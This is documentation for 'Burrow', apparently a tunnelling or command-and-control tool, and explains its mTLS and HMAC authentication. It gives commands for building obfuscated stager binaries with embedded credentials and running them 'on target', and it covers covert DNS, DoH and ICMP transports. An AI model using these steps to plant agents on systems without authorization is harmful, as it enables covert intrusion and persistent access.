# mTLS — Mutual TLS Authentication

Burrow supports mutual TLS (mTLS) across all TLS-capable transports (`raw`, `ws`, `http`, `grpc`, `quic`) and HMAC-SHA256 challenge-response authentication on cleartext transports (`dns`, `doh`, `icmp`).

mTLS can be activated in two ways:
1. **At server startup:** `burrow server --mtls` (`mtls: true` in `server.yaml`) enforces mTLS immediately before accepting any connections.
2. **Lazily at runtime via the WebUI / REST API:** Generating a payload via the WebUI **Payload Gen** panel (`POST /api/payload/gen`) automatically generates/loads the CA and upgrades active TLS listeners to mTLS in place. *(Note: the CLI command `burrow payload gen` compiles a stager binary offline on disk and does not contact or upgrade a running server.)*

---

## The Three Security Modes

| Mode | Encryption | Agent verified | Server verified | How activated |
|------|------------|----------------|-----------------|---------------|
| **mTLS** | TLS 1.2+/1.3 (or E2E ChaCha20-Poly1305 on DNS/DoH/ICMP) | CA-signed client cert (or HMAC challenge-response on DNS/DoH/ICMP) | Server cert fingerprint / CA | `burrow server --mtls` or WebUI `POST /api/payload/gen` |
| **TLS / E2E Default** | TLS 1.2+/1.3 (or E2E ChaCha20-Poly1305 on DNS/DoH/ICMP) | None — any client accepted | Agent pins server fingerprint (`--fp`) | Default startup without `--mtls` |
| **Plaintext** | None | None | None | `--no-tls` |

Both generated stagers (`burrow payload gen`) and the standalone `burrow agent` (`--client-cert`, `--client-key`, `--ca`, `--token`) can authenticate under mTLS.

---

## How It Works

### TLS Transports (`raw`, `ws`, `http`, `grpc`, `quic`)

Authentication happens during the TLS handshake:

```
AGENT                                              SERVER
  │                                                  │
  │──── TCP/UDP connect ────────────────────────────►│
  │                                                  │
  │◄═══ TLS Handshake ══════════════════════════════►│
  │     Server presents Ed25519 server cert           │
  │     Agent verifies: SHA256 fingerprint / CA       │
  │     Agent presents: CA-signed ECDSA client cert   │
  │     Server verifies: signed by ~/.burrow/ca.pem   │
  │                                                  │
  │◄═══ yamux session ══════════════════════════════►│
  │     ... all traffic flows normally ...            │
```

An agent without a valid client certificate is rejected during the TLS handshake before any application frame is processed.

### DNS, DoH, and ICMP Transports (HMAC Challenge-Response + E2E AEAD)

DNS, DoH, and ICMP have no TLS handshake, so when mTLS/auth is active, Burrow authenticates the agent using an **HMAC-SHA256 challenge-response** before negotiating the ephemeral X25519 + ChaCha20-Poly1305 E2E layer (`BC01`):

```
AGENT                                              SERVER
  │                                                  │
  │──── Reliable ARQ connect (DNS / DoH / ICMP) ────►│
  │                                                  │
  │◄─── [16-byte random challenge] ──────────────────│
  │──── [32-byte HMAC-SHA256(token, challenge)] ────►│
  │     Server verifies HMAC constant-time            │
  │     (raw token is never transmitted on wire)      │
  │                                                  │
  │◄═══ E2E X25519 + ChaCha20-Poly1305 (BC01) ══════►│
  │◄═══ yamux session ══════════════════════════════►│
```

`~/.burrow/auth-token.bin` stores `[32-byte token][8-byte expiry]` (90-day default validity) and supports rotation with a 24-hour grace period via `POST /api/auth/rotate` (accepting both the previous and new token simultaneously via `MultiChallengeVerifier`). Pass the base64-encoded 32-byte token to standalone `burrow agent` via `--token` (`auth_token` in YAML).

---

## Certificate Lifecycle

### `~/.burrow/` Material

```
~/.burrow/
  server.pem          ← Ed25519 server TLS cert (created on first server start)
  server-key.pem      ← Server TLS private key (0600)
  upgrade-key.pem     ← Ed25519 upgrade signing keypair (created on server start)
  upgrade-key.pem.pub ← Ed25519 upgrade public key (embedded in stagers)
  ca.pem              ← ECDSA P-256 CA certificate (10-year validity; created on --mtls or payload gen)
  ca-key.pem          ← CA private key (0600)
  auth-token.bin      ← 32-byte HMAC auth token + 8-byte expiry
```

> **Tip:** Start `burrow server` at least once before running offline CLI `burrow payload gen` so `server.pem` and `upgrade-key.pem.pub` exist in `~/.burrow/` for embedding.

### Agent Certificates

Each payload generation signs a fresh ECDSA P-256 leaf certificate:
- **Default validity:** 72 hours (`--expiry 24h`, `--expiry 168h`, or RFC3339 timestamp)
- **Per-payload uniqueness:** Every generated binary receives a distinct keypair

### Stager Credential Encoding

The CA cert, agent cert, agent key, upgrade public key, and auth token are XOR-encoded with a per-build random 32-byte key and injected into `cmd/stager` via `-ldflags -X`. Pass `--garble` (`use_garble: true`) when `garble` is installed to obfuscate symbols and literals during compilation.

---

## Generating a Stager Payload (`raw` and `ws`)

### Offline CLI (`burrow payload gen`)

```bash
# Default: linux/amd64, raw transport, 72h cert validity
# (Run burrow server --mtls to enforce mTLS on port 11601)
burrow payload gen --server 10.10.10.1:11601

# Windows amd64 over WebSocket with 24h cert validity
burrow payload gen --server 10.10.10.1:443 \
  --transport ws \
  --os windows \
  --arch amd64 \
  --expiry 24h \
  --output agent-win64.exe

# Darwin ARM64 with opt-in garble
burrow payload gen --server 10.10.10.1:11601 --os darwin --arch arm64 --garble
```

**Requirements:**
- Go toolchain in `PATH` and Burrow module source directory accessible
- Supported stager transports: `raw` and `ws`
- Optional: `garble` (`go install mvdan.cc/garble@latest`) when `--garble` is passed

### WebUI (Live Listener Upgrade)

The WebUI sidebar includes a **Payload Gen** panel (`raw` / `ws`). Clicking **Build** compiles and downloads the stager binary and automatically upgrades the running server's TLS listeners to mTLS in place.

### REST API

```bash
curl -X POST https://localhost:9099/api/payload/gen \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "server": "10.10.10.1:11601",
    "transport": "raw",
    "os": "linux",
    "arch": "amd64",
    "expiry": "72h",
    "use_garble": false
  }' \
  -o agent-linux-amd64 --remote-header-name
```

The response is `application/octet-stream` with `Content-Disposition: attachment; filename="burrow-agent-linux-amd64"`.

---

## Adding Listeners at Runtime

From TUI (press `l` on overview or detail view):

```
  Transport:      [raw         ◀ raw ▶       ]
  Listen Address: [0.0.0.0:11601             ]
  TLS (y/n):      [y           ◀ y ▶         ]

  enter submit │ tab/↓ next │ shift+tab/↑ prev │ space/←/→ cycle │ esc cancel
```

Manually added listeners use plain TLS unless mTLS is active on the server (`burrow server --mtls` or after WebUI `POST /api/payload/gen` upgrades active TLS listeners).

From REST API:

```bash
# Add a plain TLS listener
curl -k -X POST https://127.0.0.1:9099/api/listeners \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"transport": "raw", "addr": "0.0.0.0:11602", "tls": true, "mtls": false}'

# Add an mTLS listener (effective when mTLS is enabled via --mtls or WebUI payload gen)
curl -k -X POST https://127.0.0.1:9099/api/listeners \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"transport": "ws", "addr": "0.0.0.0:443", "tls": true, "mtls": true}'
```

---

## Server Flags

| Flag | Effect |
|------|--------|
| `--mtls` | Require CA-signed client certificates immediately at startup (and HMAC challenge-response on DNS/DoH/ICMP) |
| *(none)* | Starts with server-cert TLS (and E2E ChaCha20-Poly1305 on DNS/DoH/ICMP); upgrades to mTLS if `POST /api/payload/gen` is called |
| `--no-tls` | Disables TLS and E2E cleartext encryption |

```bash
# Enforce mTLS from startup
burrow server --listen 0.0.0.0:11601 --mtls

# Default — server TLS until WebUI payload gen
burrow server --listen 0.0.0.0:11601

# Plaintext (testing or pre-encrypted pipe)
burrow server --listen 127.0.0.1:11601 --no-tls
```

---

## Deploying the Agent

### Generated stager (`raw` / `ws`, mTLS certs embedded)

```bash
burrow server --listen 0.0.0.0:11601 --mtls
burrow payload gen --server 10.10.10.1:11601 --os linux --arch amd64

# Run on target — server address, fingerprint, and client cert are embedded
./burrow-agent-linux-amd64
```

### Standalone `burrow agent` with mTLS (`raw`, `ws`, `http`, `grpc`, `quic`)

```bash
./burrow agent --connect 10.10.10.1:11601 \
  --client-cert agent.pem \
  --client-key agent-key.pem \
  --ca ~/.burrow/ca.pem \
  --fp AB:CD:EF:01
```

### Standalone `burrow agent` with HMAC auth (`dns`, `doh`, `icmp`)

```bash
# Extract the newest active 32-byte token from ~/.burrow/auth-token.bin as base64
# (works for single 40-byte records, 80-byte rotated files, and legacy 32-byte files):
TOKEN_B64=$(tail -c 40 ~/.burrow/auth-token.bin | head -c 32 | base64 -w0)
./burrow agent --connect tunnel.example.com:53 -t dns --token "$TOKEN_B64"
```

### Standalone `burrow agent` (server TLS with fingerprint pin, before mTLS)

```bash
./burrow agent --connect 10.10.10.1:11601 --fp AB:CD:EF:01
```

---

## Compatibility: mTLS × Transports

| Transport | mTLS mechanism | Default (no `--mtls`) | `--no-tls` |
|-----------|----------------|-----------------------|------------|
| `raw` | TLS client cert | TLS + `--fp` pin | Plain TCP |
| `ws` | TLS client cert | TLS + `--fp` pin | Plain WS |
| `http` | TLS client cert | TLS + `--fp` pin | Plain HTTP |
| `grpc` | TLS client cert | TLS + `--fp` pin | Plain HTTP/2 |
| `quic` | TLS 1.3 client cert | TLS 1.3 + `--fp` pin | N/A (TLS 1.3 required) |
| `dns` | HMAC-SHA256 challenge + E2E ChaCha20-Poly1305 | E2E ChaCha20-Poly1305 | Unencrypted ARQ |
| `doh` | HMAC-SHA256 challenge + E2E ChaCha20-Poly1305 (via `dns` server) | DoH HTTPS + E2E ChaCha20-Poly1305 | DoH HTTPS only |
| `icmp` | HMAC-SHA256 challenge + E2E ChaCha20-Poly1305 | E2E ChaCha20-Poly1305 | Unencrypted ARQ |
